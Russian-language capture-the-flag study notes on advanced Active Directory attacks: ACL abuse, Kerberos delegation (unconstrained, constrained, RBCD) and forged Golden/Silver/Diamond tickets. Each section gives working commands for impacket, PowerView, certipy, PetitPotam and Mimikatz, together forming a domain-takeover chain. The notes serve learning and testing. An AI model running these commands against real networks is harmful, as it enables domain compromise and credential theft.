# 01. Active Directory Advanced: ACL Abuse и Kerberos Delegation

## Зачем это нужно
Базовая методология AD (Responder → учётка → BloodHound → Kerberoasting → DA) закрывает easy/medium AD-комнаты. Hard-комнаты почти всегда требуют понимания **конкретных механизмов прав доступа и делегирования** — именно они дают "неочевидный" путь к DA, который не находится тупым перебором.

---

## 1. ACL Abuse — злоупотребление правами доступа в AD

Каждый объект AD (пользователь, группа, компьютер, GPO) имеет **ACL (Access Control List)** — список, кто и что может с ним делать. BloodHound визуализирует эти права как рёбра графа. Ключевая задача hard-комнаты — найти цепочку из нескольких таких прав, ведущую от твоей скомпрометированной учётки до Domain Admin.

### Основные опасные права (ACE — Access Control Entry)

| Право | Что позволяет | Как эксплуатировать |
|---|---|---|
| **GenericAll** | Полный контроль над объектом | Если над пользователем — сменить пароль; если над группой — добавить себя; если над компьютером — атака через RBCD (см. ниже) |
| **GenericWrite** | Запись большинства атрибутов | Над пользователем: записать `msDS-KeyCredentialLink` (Shadow Credentials) или изменить `scriptPath` (выполнится при логине); над группой: добавить себя в члены |
| **WriteOwner** | Сменить владельца объекта | Стать владельцем → затем дать себе полный контроль через DACL |
| **WriteDACL** | Изменить сам список прав доступа объекта | Выдать себе GenericAll на объект |
| **ForceChangePassword** | Сбросить пароль без знания старого | `net rpc password` / `rpcclient` — прямая смена пароля другого пользователя |
| **AddMember** | Добавить себя/других в группу | Прямое расширение прав через членство в привилегированной группе |
| **ReadLAPSPassword** | Читать пароли LAPS (Local Administrator Password Solution) | Получить локальный admin-пароль на конкретном компьютере |

### Практический пример цепочки (типичный hard-сценарий)
```
Твоя учётка (user1)
   │ GenericWrite over group "IT_Support"
IT_Support (группа)
   │ WriteDACL over computer "SRV-WEB01"
SRV-WEB01 (компьютер)
   │ уязвим для RBCD → эскалация до SYSTEM на SRV-WEB01
   │ SRV-WEB01 имеет Unconstrained Delegation
   │ → на нём кэшируется TGT администратора домена при логине
   │ → извлечение TGT → Golden/Silver Ticket → Domain Admin
```
BloodHound строит именно такие цепочки автоматически (`Shortest Path to Domain Admins`), но нужно понимать **каждый шаг**, чтобы уметь его выполнить руками, когда автоматика (например, BloodHound недоступен на цели) не подходит.

### Инструменты эксплуатации ACL
```bash
# Смена пароля через ForceChangePassword
net rpc password "targetuser" "NewPassword123!" -U "domain.local"/"user1"%"password" -S dc.domain.local

# Добавление себя в группу (AddMember)
impacket-net group "IT_Support" /add /member:user1 -dc-ip DC_IP -k

# WriteDACL → выдать себе GenericAll через PowerView
Add-DomainObjectAcl -TargetIdentity "SRV-WEB01" -PrincipalIdentity "user1" -Rights All

# Shadow Credentials (через GenericWrite на msDS-KeyCredentialLink)
certipy shadow auto -account 'targetuser' -u 'user1@domain.local' -p 'password'
```

---

## 2. Kerberos Delegation — три типа, три вектора атаки

Делегирование позволяет службе действовать **от имени пользователя** при обращении к другому ресурсу (например, веб-сервер обращается к базе данных от имени залогинившегося пользователя).

### Unconstrained Delegation (неограниченное делегирование)
Самый опасный тип. Компьютер/служба с этим флагом **кэширует TGT (Ticket Granting Ticket) любого пользователя**, который к нему аутентифицируется — включая администраторов домена.

**Атака:**
```
1. Найти компьютер с TRUSTED_FOR_DELEGATION флагом (unconstrained)
2. Скомпрометировать этот компьютер (получить локальный admin/SYSTEM)
3. Заставить администратора домена аутентифицироваться на этом компьютере
   (например, через Printer Bug / PetitPotam — принуждение аутентификации через RPC)
4. Извлечь его TGT из памяти (Mimikatz: sekurlsa::tickets)
5. Pass-the-Ticket этим TGT → полный доступ от имени администратора домена
```
```bash
# Принуждение DC аутентифицироваться на скомпрометированном хосте (PetitPotam)
python3 PetitPotam.py -u user1 -p password ATTACKER_HOST DC_IP

# Извлечение и использование тикета (Mimikatz на скомпрометированном хосте)
sekurlsa::tickets /export
kerberos::ptt ticket.kirbi
```

### Constrained Delegation (ограниченное делегирование)
Служба может выступать от имени пользователя, но **только к заранее определённому списку служб** (атрибут `msDS-AllowedToDelegateTo`). Если у скомпрометированной учётки есть право на constrained delegation:

```bash
# S4U2Self + S4U2Proxy — получить тикет "от имени" администратора к разрешённому сервису
impacket-getST -spn "cifs/target.domain.local" -impersonate "Administrator" \
  domain.local/svc_account:password
```

### RBCD (Resource-Based Constrained Delegation)
Направление доверия **обратное** обычному constrained delegation — не служба говорит "кому я могу делегировать", а ресурс говорит "кому я доверяю делегирование к себе" (атрибут `msDS-AllowedToActOnBehalfOfOtherIdentity` на самом ресурсе).

**Ключевая атака (частая находка в hard-комнатах):** если у тебя есть **GenericWrite/GenericAll на компьютерный объект**, ты можешь настроить RBCD на этот компьютер от имени контролируемой тобой учётки (даже создав свою собственную machine account, если разрешено `ms-DS-MachineAccountQuota`), а затем через S4U2Self/S4U2Proxy получить доступ к этому компьютеру **от имени любого пользователя**, включая администратора.

```bash
# 1. Создать свою machine account (по умолчанию любой юзер домена может создать до 10)
impacket-addcomputer domain.local/user1:password -computer-name 'ATTACKERPC$' -computer-pass 'Password123!'

# 2. Настроить RBCD на целевой компьютер (используя найденное GenericWrite право)
impacket-rbcd -delegate-from 'ATTACKERPC$' -delegate-to 'TARGETPC$' -action write domain.local/user1:password

# 3. Получить тикет "от имени" администратора к целевому компьютеру
impacket-getST -spn "cifs/targetpc.domain.local" -impersonate "Administrator" \
  -dc-ip DC_IP domain.local/'ATTACKERPC$':'Password123!'

# 4. Использовать полученный тикет
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass domain.local/Administrator@targetpc.domain.local
```

---

## 3. Golden Ticket / Silver Ticket / Diamond Ticket — билеты Kerberos

### Golden Ticket
Если получен хеш **krbtgt** учётки (учётка, подписывающая ВСЕ Kerberos-тикеты в домене) — можно создать полностью поддельный TGT для **любого** пользователя (даже несуществующего), с любыми группами/правами, действующий, пока не сменится пароль krbtgt (обычно очень редко).
```bash
# Получение хеша krbtgt (требует уже DA-уровня доступа, обычно через DCSync)
impacket-secretsdump domain.local/Administrator:password@DC_IP

# Создание Golden Ticket
impacket-ticketer -nthash KRBTGT_HASH -domain-sid S-1-5-21-XXX -domain domain.local Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass domain.local/Administrator@DC_IP
```

### Silver Ticket
Использует хеш учётки **конкретной службы** (например, компьютерный аккаунт), а не krbtgt — даёт доступ только к этой конкретной службе, но не требует связи с DC для проверки (KDC не участвует в проверке service ticket) — тише, чем Golden Ticket.

### Diamond Ticket
Более скрытный вариант Golden Ticket — модифицирует легитимный тикет вместо создания полностью нового с нуля, что усложняет детектирование (у Golden Ticket есть характерные аномалии, которые ищут SIEM-правила).

---

## 4. Практический подход к hard AD-комнате (последовательность мышления)

```
1. Начальная разведка без учётки: Responder, null session, kerbrute userenum
2. Получена первая учётка → BloodHound-сбор данных полностью
3. Загрузить данные в BloodHound GUI, посмотреть "Shortest Paths to Domain Admins"
4. Если путь не находится автоматически → искать вручную:
   - Kerberoastable/AS-REP roastable учётки
   - Компьютеры с Unconstrained Delegation (BloodHound: "TRUSTED_FOR_DELEGATION")
   - ACL-права текущей учётки на группы/пользователей/компьютеры (BloodHound: Outbound Object Control)
   - ADCS-сервер в сети (см. следующий файл про ESC1-8)
5. Выполнить найденную цепочку шаг за шагом, перепроверяя BloodHound после каждого нового доступа
   (новые скомпрометированные учётки могут открыть новые пути в графе)
```

**Ключевая ошибка новичков на hard AD-комнатах:** остановиться после первого Kerberoasting/AS-REP roasting, если пароль не взломался по rockyou — hard-комнаты почти всегда требуют именно ACL/delegation цепочку, а не просто взлом слабого пароля.
